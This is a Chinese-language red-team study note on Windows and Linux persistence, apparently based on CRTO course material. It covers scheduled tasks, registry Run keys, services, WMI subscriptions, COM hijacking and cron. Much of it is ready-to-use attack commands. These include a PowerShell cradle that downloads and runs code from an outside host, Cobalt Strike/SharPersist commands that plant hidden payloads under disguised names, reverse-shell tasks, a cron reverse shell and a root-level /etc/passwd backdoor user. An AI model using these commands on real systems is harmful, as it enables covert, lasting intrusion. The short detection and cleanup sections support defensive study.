# 03 - 持久化 (Persistence)

> 来源: CRTO I Ch6, Ch8; 进攻辅助表(WINDOWS.md)
> 目标: 计划任务、服务、注册表、WMI事件订阅、COM劫持、Beacon持久化、OPSEC注意事项

---

## 1. 持久化概述

**持久化** — 重新获得或维持对被入侵机器访问的方法，无需再次执行初始入侵步骤。

**持久化决策考虑**:
- 工作站易变性(用户注销/重启)
- 初始访问途径(钓鱼 > 需要持久化；Assumed Breach > 较不紧迫)
- 威胁模拟需求
- 检测风险 vs 保持访问的平衡

**持久化级别**:
- **用户态**: 作为当前用户上下文执行 (HKCU注册表, 启动文件夹, 用户计划任务)
- **提升态 (SYSTEM)**: 需要本地管理员权限 (HKLM注册表, 系统服务, WMI事件)

---

## 2. 计划任务持久化

### 2.1 用户态计划任务

**触发器类型**:
- 基于时间 (每小时/每天/每周)
- 用户登录时
- 计算机空闲时
- 计算机锁定时
- 上述组合

**使用 SharPersist 创建**:

```powershell
# 准备Base64编码的PowerShell payload (Unicode编码)
$command = 'IEX (New-Object Net.WebClient).DownloadString("http://nickelviper.com/a")'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($command)
$encodedCommand = [Convert]::ToBase64String($bytes)
```

```bash
# Linux中编码
echo -n 'IEX (New-Object Net.WebClient).DownloadString("http://nickelviper.com/a")' | iconv -t UTF-16LE | base64 -w 0
```

**Cobalt Strike Beacon执行**:
```
beacon> execute-assembly C:\Tools\SharPersist\SharPersist\bin\Release\SharPersist.exe -t schtask -c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -a "-nop -w hidden -enc <base64>" -n "Updater" -m add -o hourly
```

**参数说明**:
- `-t schtask`: 计划任务技术
- `-c`: 要执行的命令
- `-a`: 命令参数
- `-n`: 任务名称 (伪装为 `Updater`)
- `-m add`: 添加任务 (也可 `remove` / `check` / `list`)
- `-o hourly`: 每小时触发

**手动创建计划任务**:
```cmd
schtasks /create /tn "rev_shell" /tr "C:\programdata\rev.exe" /sc minute /mo 1 /ru "SYSTEM"
```

**查看和触发**:
```cmd
schtasks /query /fo LIST /v
schtasks /run /tn "任务名"
```

---

## 3. 启动文件夹持久化

### 3.1 用户启动文件夹

位置: `C:\Users\<用户名>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup`

**使用 SharPersist**:
```
beacon> execute-assembly C:\Tools\SharPersist\SharPersist\bin\Release\SharPersist.exe -t startupfolder -c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -a "-nop -w hidden -enc <base64>" -f "UserEnvSetup" -m add
```

- `-f`: 快捷方式文件名 (伪装为 `UserEnvSetup`)
- 输出: `[+] LNK File created in: C:\Users\bfarmer\...\Startup`

触发: 用户注销后重新登录

---

## 4. 注册表持久化

### 4.1 HKCU 自启动

注册表位置: `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`

**使用 SharPersist**:
```
beacon> execute-assembly C:\Tools\SharPersist\SharPersist\bin\Release\SharPersist.exe -t reg -c "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -a "-nop -w hidden -enc <base64>" -k "hkcurun" -v "Updater" -m add
```

**参数说明**:
- `-k hkcurun`: 注册表键 (hkcurun / hklmrun)
- `-v "Updater"`: 值名称

### 4.2 HKCU vs HKLM 自启动

| 类型 | 触发条件 | 执行上下文 |
|------|----------|-----------|
| HKCU Autorun | 配置单元所有者登录 | 该用户上下文 |
| HKLM Autorun | **任何用户**登录 | 登录用户上下文 (非SYSTEM) |

**重要误解**: HKLM Autorun **不会**以SYSTEM身份执行！它只是任何用户登录时触发，但仍以登录用户权限运行。

### 4.3 其他注册表持久化位置

```
HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce
HKLM\Software\Microsoft\Windows\CurrentVersion\Run
HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce
HKCU\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Userinit
HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell
```

---

## 5. Windows 服务持久化

### 5.1 创建自定义服务 (SYSTEM级)

需要高完整性(管理员) Beacon。

**注意**: SYSTEM进程无法向Web代理认证，必须使用P2P (SMB/TCP) 或 DNS Beacon。

**使用 SharPersist**:
```
beacon> upload C:\Payloads\tcp-local_x64.svc.exe
beacon> mv tcp-local_x64.svc.exe legit-svc.exe

beacon> execute-assembly C:\Tools\SharPersist\SharPersist\bin\Release\SharPersist.exe -t service -c "C:\Windows\legit-svc.exe" -n "legit" -m add
```

**服务属性**:
- 状态: STOPPED
- 启动类型: AUTO_START
- 触发: 机器重启时自动启动
- 连接: `beacon> connect localhost 4444`

### 5.2 服务属性速查

| 属性 | 说明 |
|------|------|
| **Binary Path** | 服务可执行文件路径 |
| **Startup Type** | Automatic / Auto(Delayed) / Manual / Disabled |
| **Service Status** | Running / Stopped / StartPending / StopPending |
| **Log On As** | 服务运行账户 (可能是SYSTEM或域账户) |
| **Dependencies** | 依赖和被依赖的服务 |

### 5.3 利用服务进行持久化 (权限提升后的变体)

之前用于权限提升的服务操控技术也可用于持久化:
- **未引用路径 + 可写目录**: 放置恶意二进制
- **弱服务权限**: 修改 binPath
- **弱二进制权限**: 覆盖服务二进制

**OPSEC**: 创建新服务 > 修改现有服务 > 破坏合法服务

---

## 6. WMI 事件订阅持久化

### 6.1 WMI 持久化三要素

| 类 | 用途 |
|----|------|
| `__EventConsumer` | 执行的操作 (payload执行) |
| `__EventFilter` | 触发器条件 (WMI查询) |
| `__FilterToConsumerBinding` | 将Consumer和Filter绑定 |

### 6.2 触发器示例

- **特定进程启动**: `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name='notepad.exe'`
- **用户登录**: `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_LogonSession'`
- **USB设备插入**: `SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_DiskDrive'`
- **特定时间**: `SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Hour=14 AND TargetInstance.Minute=30`

### 6.3 使用 PowerLurk 创建

```
beacon> upload C:\Payloads\dns-beacon.exe C:\Windows\dns-beacon.exe

beacon> powershell-import C:\Tools\PowerLurk.ps1
beacon> powershell Register-MaliciousWmiEvent -EventName WmiBackdoor -PermanentCommand "C:\Windows\dns-beacon.exe" -Trigger ProcessStart -ProcessName notepad.exe
```

### 6.4 清理

```
beacon> powershell Unregister-MaliciousWmiEvent -EventName WmiBackdoor
```

**OPSEC**: 使用DNS Beacon (不需要代理认证，避免HTTP Beacon的代理问题)

---

## 7. COM 劫持持久化

### 7.1 COM劫持原理

查找应用程序尝试加载但不存在的COM对象 ("被遗弃"键)，在HKCU中创建对应的注册表项指向恶意DLL。

**因为HKCU优先级高于HKLM**，用户自己的COM注册会覆盖系统注册。

### 7.2 使用 Process Monitor 发现可劫持COM

**过滤条件**:
- 操作: `RegOpenKey`
- 结果: `NAME NOT FOUND`
- 路径: 以 `InprocServer32` 结尾

### 7.3 实施COM劫持

```powershell
# 创建HKCU中的COM注册项
New-Item -Path "HKCU:\Software\Classes\CLSID\{CLSID}" -Force
New-Item -Path "HKCU:\Software\Classes\CLSID\{CLSID}\InprocServer32" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\CLSID\{CLSID}\InprocServer32" -Name "(Default)" -Value "C:\Tools\beacon.dll"
```

### 7.4 利用计划任务触发COM

许多Windows默认任务使用COM对象而非磁盘二进制文件:

```powershell
$tasks = Get-ScheduledTask | Where-Object { $_.Actions.ClassId -ne $null }
```

**示例**: `MsCtfMonitor` — 任何用户登录时触发，可作为重启持久化。

### 7.5 COM劫持OPSEC

- **选择低频触发**: 避免每几秒加载一次的CLSID → 进程稳定性风险 + 高检测率
- **选择常用应用触发**: Word/Excel/Outlook打开时加载
- **清理**: 删除HKCU注册表项 + 删除DLL

---

## 8. Beacon 持久化方法

### 8.1 Cobalt Strike 内置方法

Cobalt Strike 本身不包含专门的持久化命令。所有持久化通过以下方式实现:
- `execute-assembly` + SharPersist
- `powershell` + 自定义脚本
- `upload` + `run` 手动配置

### 8.2 载荷格式选择

| 场景 | 推荐载荷格式 |
|------|-------------|
| 用户态持久化 | PowerShell cradle / HTA |
| SYSTEM态持久化 | SVC EXE / TCP Beacon |
| 有Web代理环境 | DNS Beacon / P2P Beacon |
| 无出站访问 | SMB Beacon (链接到出口Beacon) |

### 8.3 持久化组合策略

```
1. 主要持久化: Windows服务 (SYSTEM级, AUTO_START)
2. 备用持久化: WMI事件订阅 (用户登录触发)
3. 备用持久化: COM劫持 + 计划任务 (低频触发)
4. 快速恢复: 注册表自启动 + 计划任务 (用户态)
```

---

## 9. Linux 持久化

### 9.1 SSH 密钥

```bash
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI..." >> /root/.ssh/authorized_keys
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI..." >> ~/.ssh/authorized_keys
```

### 9.2 Cron 计划任务

```bash
echo "* * * * * /tmp/rev.elf" | crontab -
# 或编辑
crontab -e
```

**检查现有Cron**:
```bash
grep "CRON" /var/log/syslog
cat /etc/crontab
ls -lah /etc/cron*
```

### 9.3 用户添加 (passwd修改)

```bash
# 添加root权限用户
echo "root2:Fdzt.eqJQ4s0g:0:0:root:/root:/bin/bash" >> /etc/passwd
```

### 9.4 Systemd 服务

类似Windows服务，创建systemd unit文件实现开机自启:
```
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/local/bin/update-service
Restart=always

[Install]
WantedBy=multi-user.target
```

---

## 10. OPSEC 注意事项

### 10.1 通用OPSEC准则

1. **最小化磁盘写入**: 尽量避免将payload写入磁盘
2. **使用合法名称**: 伪装为Windows/第三方软件组件名
3. **清理元数据**: 移除文档中的个人信息
4. **避免高频触发**: 降低检测面
5. **使用目标环境已有机制**: 如目标使用SCCM/GPO，考虑借用

### 10.2 持久化选择决策矩阵

| 方法 | 权限需求 | 持久性 | 隐蔽性 | 复杂度 |
|------|---------|--------|--------|--------|
| 计划任务 (用户态) | 用户 | 中 | 中 | 低 |
| 启动文件夹 | 用户 | 低 | 低 | 低 |
| 注册表 HKCU Run | 用户 | 高 | 中 | 低 |
| 注册表 HKLM Run | 管理员 | 高 | 中 | 低 |
| Windows服务 | SYSTEM | 最高 | 中 | 中 |
| WMI事件订阅 | SYSTEM | 高 | 高 | 高 |
| COM劫持 | 用户 | 中-高 | 高 | 高 |

### 10.3 蓝队检测视角

**易检测持久化**:
- 异常的注册表Run键
- 非标准命名的计划任务
- 用户目录中的可执行文件
- 新增的Windows服务

**难检测持久化**:
- 使用合法COM对象的COM劫持
- 模仿现有任务名称的WMI事件
- 伪装为系统组件的服务

### 10.4 清理原则

- 行动结束后移除所有持久化机制
- 恢复所有修改的配置
- 删除上传的文件和载荷
- 清理注册表修改
- 记录所有持久化安装的确切位置和参数

---

## 参考来源

- CRTO I Chapter 6: Host Persistence
- CRTO I Chapter 8: Host Persistence (Reprised)
- SharPersist (FireEye) — Windows Persistence Toolkit
- PowerLurk — WMI Event Subscription工具
- Process Monitor (Sysinternals) — COM劫持发现
- 进攻辅助表: WINDOWS.md
- 进攻辅助表: LINUX.md
